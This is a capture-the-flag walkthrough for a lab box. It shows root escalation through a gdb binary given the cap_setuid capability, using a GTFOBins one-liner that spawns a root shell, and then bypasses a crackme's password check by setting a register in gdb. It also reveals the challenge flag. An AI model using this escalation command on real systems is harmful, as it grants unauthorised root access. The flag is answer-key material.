* **Difficulty**: Medium
* **Categories**: Capabilities
* **Description**: The user can escalate privileges due to a binary with misconfigured capabilities.
* **Author**: malwaredetective

After logging into the box, you’ll find a classic “crackme” binary challenge and a message in your home directory:

```bash
hacker@root-crawler-level-8:~$ ls -l
total 24
-rw-r--r-- 1 hacker hacker    76 Jun 22 20:00 challenge.txt
-rwxr-xr-x 1 hacker hacker 16464 Jun 22 20:00 crackme
lrwxrwxrwx 1 hacker hacker    12 Jun 22 20:00 gdb -> /usr/bin/gdb
```

```bash
hacker@root-crawler-level-8:~$ cat challenge.txt
Can you reverse engineer this classic 'crackme' challenge and get the flag?
```

Enumerating for binaries with unusual capabilities reveals extended permissions of `/usr/bin/gdb`. 

```bash
hacker@root-crawler-level-8:~$ getcap -r / 2>/dev/null
/usr/bin/gdb cap_setuid=ep
```

Cross-referencing this find with GTFOBins: https://gtfobins.github.io/gtfobins/gdb/#capabilities provides us with the following command to escalate our privileges: `./gdb -nx -ex 'python import os; os.setuid(0)' -ex '!sh' -ex quit`.

```bash
hacker@root-crawler-level-8:~$ ./gdb -nx -ex 'python import os; os.setuid(0)' -ex '!sh' -ex quit
GNU gdb (Ubuntu 15.0.50.20240403-0ubuntu1) 15.0.50.20240403-git
Copyright (C) 2024 Free Software Foundation, Inc.
License GPLv3+: GNU GPL version 3 or later <http://gnu.org/licenses/gpl.html>
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.
Type "show copying" and "show warranty" for details.
This GDB was configured as "x86_64-linux-gnu".
Type "show configuration" for configuration details.
For bug reporting instructions, please see:
<https://www.gnu.org/software/gdb/bugs/>.
Find the GDB manual and other documentation resources online at:
    <http://www.gnu.org/software/gdb/documentation/>.

For help, type "help".
Type "apropos word" to search for commands related to "word".
# id
uid=0(root) gid=1001(hacker) groups=1001(hacker)
```

As a bonus challenge, lets try solving the "crackme" challenge binary. When executed, the binary asks the user to input a password. 

```bash
hacker@root-crawler-level-8:~$ ./crackme
Enter password: letmein123
Wrong password.
```

Let's open the binary with `gdb` and try setting a breakpoint on the `main` function.

```bash
hacker@root-crawler-level-8:~$ ./gdb crackme
GNU gdb (Ubuntu 15.0.50.20240403-0ubuntu1) 15.0.50.20240403-git
Copyright (C) 2024 Free Software Foundation, Inc.
License GPLv3+: GNU GPL version 3 or later <http://gnu.org/licenses/gpl.html>
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.
Type "show copying" and "show warranty" for details.
This GDB was configured as "x86_64-linux-gnu".
Type "show configuration" for configuration details.
For bug reporting instructions, please see:
<https://www.gnu.org/software/gdb/bugs/>.
Find the GDB manual and other documentation resources online at:
    <http://www.gnu.org/software/gdb/documentation/>.

For help, type "help".
Type "apropos word" to search for commands related to "word"...
Reading symbols from crackme...

This GDB supports auto-downloading debuginfo from the following URLs:
  <https://debuginfod.ubuntu.com>
Enable debuginfod for this session? (y or [n]) y
Debuginfod has been enabled.
To make this setting permanent, add 'set debuginfod enabled on' to .gdbinit.
Downloading separate debug info for /home/hacker/crackme
(No debugging symbols found in crackme)
```

```bash
(gdb) break main
Breakpoint 1 at 0x12c0
```

Now lets `run` the binary until we reach out breakpoint:

```bash
(gdb) run
Starting program: /home/hacker/crackme
warning: Error disabling address space randomization: Operation not permitted
warning: opening /proc/self/mem file failed: Permission denied (13)
Downloading separate debug info for system-supplied DSO at 0x7ffd9c7bf000
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".

Breakpoint 1, 0x000056cfeb81b2c0 in main ()
```

Let's review the assembly instructions using `disas main`: 

```gdb
(gdb) disas main
Dump of assembler code for function main:
   0x000056cfeb81b2b8 <+0>:     endbr64
   0x000056cfeb81b2bc <+4>:     push   %rbp
   0x000056cfeb81b2bd <+5>:     mov    %rsp,%rbp
=> 0x000056cfeb81b2c0 <+8>:     sub    $0x70,%rsp
   0x000056cfeb81b2c4 <+12>:    mov    %fs:0x28,%rax
   0x000056cfeb81b2cd <+21>:    mov    %rax,-0x8(%rbp)
   0x000056cfeb81b2d1 <+25>:    xor    %eax,%eax
   0x000056cfeb81b2d3 <+27>:    movabs $0x30383220373031,%rax
   0x000056cfeb81b2dd <+37>:    mov    %rax,-0x68(%rbp)
   0x000056cfeb81b2e1 <+41>:    movl   $0x0,-0x6c(%rbp)
   0x000056cfeb81b2e8 <+48>:    jmp    0x56cfeb81b306 <main+78>
   0x000056cfeb81b2ea <+50>:    mov    -0x6c(%rbp),%eax
   0x000056cfeb81b2ed <+53>:    cltq
   0x000056cfeb81b2ef <+55>:    movzbl -0x68(%rbp,%rax,1),%eax
   0x000056cfeb81b2f4 <+60>:    xor    $0x55,%eax
   0x000056cfeb81b2f7 <+63>:    mov    %eax,%edx
   0x000056cfeb81b2f9 <+65>:    mov    -0x6c(%rbp),%eax
   0x000056cfeb81b2fc <+68>:    cltq
   0x000056cfeb81b2fe <+70>:    mov    %dl,-0x60(%rbp,%rax,1)
   0x000056cfeb81b302 <+74>:    addl   $0x1,-0x6c(%rbp)
   0x000056cfeb81b306 <+78>:    cmpl   $0x6,-0x6c(%rbp)
   0x000056cfeb81b30a <+82>:    jle    0x56cfeb81b2ea <main+50>
   0x000056cfeb81b30c <+84>:    movb   $0x0,-0x59(%rbp)
   0x000056cfeb81b310 <+88>:    lea    0xd19(%rip),%rax        # 0x56cfeb81c030
   0x000056cfeb81b317 <+95>:    mov    %rax,%rdi
   0x000056cfeb81b31a <+98>:    mov    $0x0,%eax
   0x000056cfeb81b31f <+103>:   call   0x56cfeb81b0d0 <printf@plt>
   0x000056cfeb81b324 <+108>:   mov    0x2d25(%rip),%rax        # 0x56cfeb81e050 <stdout@GLIBC_2.2.5>
   0x000056cfeb81b32b <+115>:   mov    %rax,%rdi
   0x000056cfeb81b32e <+118>:   call   0x56cfeb81b110 <fflush@plt>
   0x000056cfeb81b333 <+123>:   mov    0x2d26(%rip),%rdx        # 0x56cfeb81e060 <stdin@GLIBC_2.2.5>
   0x000056cfeb81b33a <+130>:   lea    -0x50(%rbp),%rax
   0x000056cfeb81b33e <+134>:   mov    $0x40,%esi
   0x000056cfeb81b343 <+139>:   mov    %rax,%rdi
   0x000056cfeb81b346 <+142>:   call   0x56cfeb81b0f0 <fgets@plt>
   0x000056cfeb81b34b <+147>:   test   %rax,%rax
   0x000056cfeb81b34e <+150>:   jne    0x56cfeb81b366 <main+174>
   0x000056cfeb81b350 <+152>:   lea    0xcea(%rip),%rax        # 0x56cfeb81c041
   0x000056cfeb81b357 <+159>:   mov    %rax,%rdi
   0x000056cfeb81b35a <+162>:   call   0x56cfeb81b0b0 <puts@plt>
   0x000056cfeb81b35f <+167>:   mov    $0x1,%eax
   0x000056cfeb81b364 <+172>:   jmp    0x56cfeb81b3b8 <main+256>
   0x000056cfeb81b366 <+174>:   lea    -0x50(%rbp),%rax
   0x000056cfeb81b36a <+178>:   lea    0xce5(%rip),%rdx        # 0x56cfeb81c056
   0x000056cfeb81b371 <+185>:   mov    %rdx,%rsi
   0x000056cfeb81b374 <+188>:   mov    %rax,%rdi
   0x000056cfeb81b377 <+191>:   call   0x56cfeb81b0e0 <strcspn@plt>
   0x000056cfeb81b37c <+196>:   movb   $0x0,-0x50(%rbp,%rax,1)
   0x000056cfeb81b381 <+201>:   lea    -0x60(%rbp),%rdx
   0x000056cfeb81b385 <+205>:   lea    -0x50(%rbp),%rax
   0x000056cfeb81b389 <+209>:   mov    %rdx,%rsi
   0x000056cfeb81b38c <+212>:   mov    %rax,%rdi
   0x000056cfeb81b38f <+215>:   call   0x56cfeb81b100 <strcmp@plt>
   0x000056cfeb81b394 <+220>:   test   %eax,%eax
   0x000056cfeb81b396 <+222>:   jne    0x56cfeb81b3a4 <main+236>
   0x000056cfeb81b398 <+224>:   mov    $0x0,%eax
   0x000056cfeb81b39d <+229>:   call   0x56cfeb81b209 <print_flag>
   0x000056cfeb81b3a2 <+234>:   jmp    0x56cfeb81b3b3 <main+251>
   0x000056cfeb81b3a4 <+236>:   lea    0xcad(%rip),%rax        # 0x56cfeb81c058
   0x000056cfeb81b3ab <+243>:   mov    %rax,%rdi
   0x000056cfeb81b3ae <+246>:   call   0x56cfeb81b0b0 <puts@plt>
```

Next, lets set a breakpoint at the address where the string compare: `strcmp` function is called. This is most likely when password is checked.

```bash
(gdb) break *0x56cfeb81b100
Breakpoint 2 at 0x56cfeb81b100
```

Now let's `continue` the execution of our program and input a password. If we configured our breakpoint successfully, we should get stopped at the call to the `strcmp` function. 

```bash
(gdb) continue
Continuing.
Enter password: letmein

Breakpoint 2, 0x000056cfeb81b100 in strcmp@plt ()
```

Now lets use `stepi` and `finish` to move forward to the next instruction. If you refer back to our assembly, our program should now be comparing the results of our string compare function `test  %eax,%eax` to identify if our password was valid. We can manipulate this instruction by modifying the value of the `EAX` register.

```bash
(gdb) set $eax=0
(gdb) continue
Continuing.
Congratulations! Here is your flag:
flag{GBD_me_crazy_with_those_skills}
[Inferior 1 (process 62) exited normally]
```





